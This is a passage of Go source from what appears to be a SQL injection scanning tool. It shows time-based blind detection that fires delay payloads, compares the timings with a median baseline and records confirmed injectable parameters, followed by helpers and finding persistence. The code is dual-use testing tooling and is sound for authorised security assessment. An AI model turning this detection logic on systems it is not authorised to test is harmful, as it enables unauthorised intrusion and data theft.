	// Warm up first: on a cold runner the very first request pays connection
	// setup and would otherwise be mistaken for an already-slow server.
	if r := e.fire(ctx, t, p, p.Value); r.Err != nil {
		return
	}
	var baseline []float64
	for i := 0; i < 5; i++ {
		r := e.fire(ctx, t, p, p.Value)
		if r.Err != nil || r.Delayed {
			return
		}
		baseline = append(baseline, float64(r.Elapsed.Milliseconds()))
	}
	// Use the median, not the mean: one jittery sample must not decide whether
	// the target can be timed at all (this is what made the signal flaky on
	// shared CI runners).
	baseMean := median(baseline)
	// A server that is slower than the injected delay cannot give a trustworthy
	// timing signal. The threshold is relative to the delay for that reason.
	if baseMean > delayMs*1.2 {
		return
	}

	for _, pl := range set.For("time", p.Value, 0) {
		for _, variant := range boundaryVariants(pl.SQL, p.Value) {
			payloadSQL := e.payload(variant.SQL)
			var delayed []float64
			hits := 0
			for i := 0; i < 3; i++ {
				r := e.fire(ctx, t, p, payloadSQL)
				// A response that outlived the read timeout is reported as an error
				// by the HTTP stack, but the wait *is* the signal a delay payload
				// produces. Dropping it made time-based detection depend on the
				// configured timeout being longer than the injected delay.
				if r.Err != nil && !r.Delayed {
					break
				}
				delayed = append(delayed, float64(r.Elapsed.Milliseconds()))
				// Judge each probe against the target's own baseline, so a target
				// that answers in 8ms and one that answers in 300ms both work.
				if r.Delayed || float64(r.Elapsed.Milliseconds()) >= baseMean+delayMs*0.55 {
					hits++
				}
			}
			// Require at least 2 of 3 probes to show the delay: one slow outlier
			// is usually jitter, not an injection.
			if hits < 2 || len(delayed) < 2 {
				continue
			}
			v, err := kernel.TimeOracle(baseline, delayed, delayMs)
			if err != nil {
				continue
			}
			if v["injectable"] == true {
				e.add(Finding{
					URL: t.URL(), Param: p.Name, Location: p.Location, Technique: "time-based blind",
					Confidence: 90, Payload: payloadSQL, Boundary: variant.Tag, DBMS: e.ResolvedDBMS(),
					Evidence: fmt.Sprintf("delta=%.0fms t=%.1f hits=%d/3", num(v["delta_ms"]), num(v["t"]), hits),
					Tamper:   e.Chain,
				})
				return
			}
		}
	}
}

func median(v []float64) float64 {
	if len(v) == 0 {
		return 0
	}
	c := append([]float64(nil), v...)
	sort.Float64s(c)
	return c[len(c)/2]
}

// ---------------------------------------------------------------- helpers

func str(v any) string {
	if s, ok := v.(string); ok {
		return s
	}
	return ""
}
func num(v any) float64 {
	switch n := v.(type) {
	case float64:
		return n
	case int:
		return float64(n)
	case int64:
		return float64(n)
	}
	return 0
}
func abs(n int) int {
	if n < 0 {
		return -n
	}
	return n
}
func max(a, b int) int {
	if a > b {
		return a
	}
	return b
}
func min(a, b int) int {
	if a < b {
		return a
	}
	return b
}

var _ = sha256.Sum256
var _ = binary.BigEndian

// parseErrors reports whether --parse-errors was given.
func (e *Engine) parseErrors() bool { return parseErrorsFlag(e.Opts) }

// HookRunner runs the preprocess hook.
type HookRunner interface {
	Preprocess(ctx context.Context, script, payload string) (string, error)
}

// ctx returns the run context, or a background one in tests.
func (e *Engine) ctx() context.Context {
	if e.BaseCtx != nil {
		return e.BaseCtx
	}
	return context.Background()
}

// ---------------------------------------------------------------- resume

// FindingsJSON renders findings for the session store. The store keeps the
// detector's own JSON so a resumed finding means exactly what it meant live.
func FindingsJSON(list []Finding) []json.RawMessage {
	out := make([]json.RawMessage, 0, len(list))
	for _, f := range list {
		if b, err := json.Marshal(f); err == nil {
			out = append(out, b)
		}
	}
	return out
}

// RestoreFindings turns stored JSON back into findings, skipping anything that
// does not decode: a corrupt record must not invent a vulnerability.
func RestoreFindings(raw []json.RawMessage) []Finding {
	out := make([]Finding, 0, len(raw))
	for _, b := range raw {
		var f Finding
		if json.Unmarshal(b, &f) == nil && f.URL != "" && f.Technique != "" {
			out = append(out, f)
		}
	}
	return out
}

// AddFindings installs findings restored from a previous run, without logging
// them a second time as if they had just been discovered.
func (e *Engine) AddFindings(list []Finding) {
	if len(list) == 0 {
		return
	}
	e.mu.Lock()
	e.findings = append(e.findings, list...)
	e.mu.Unlock()
}
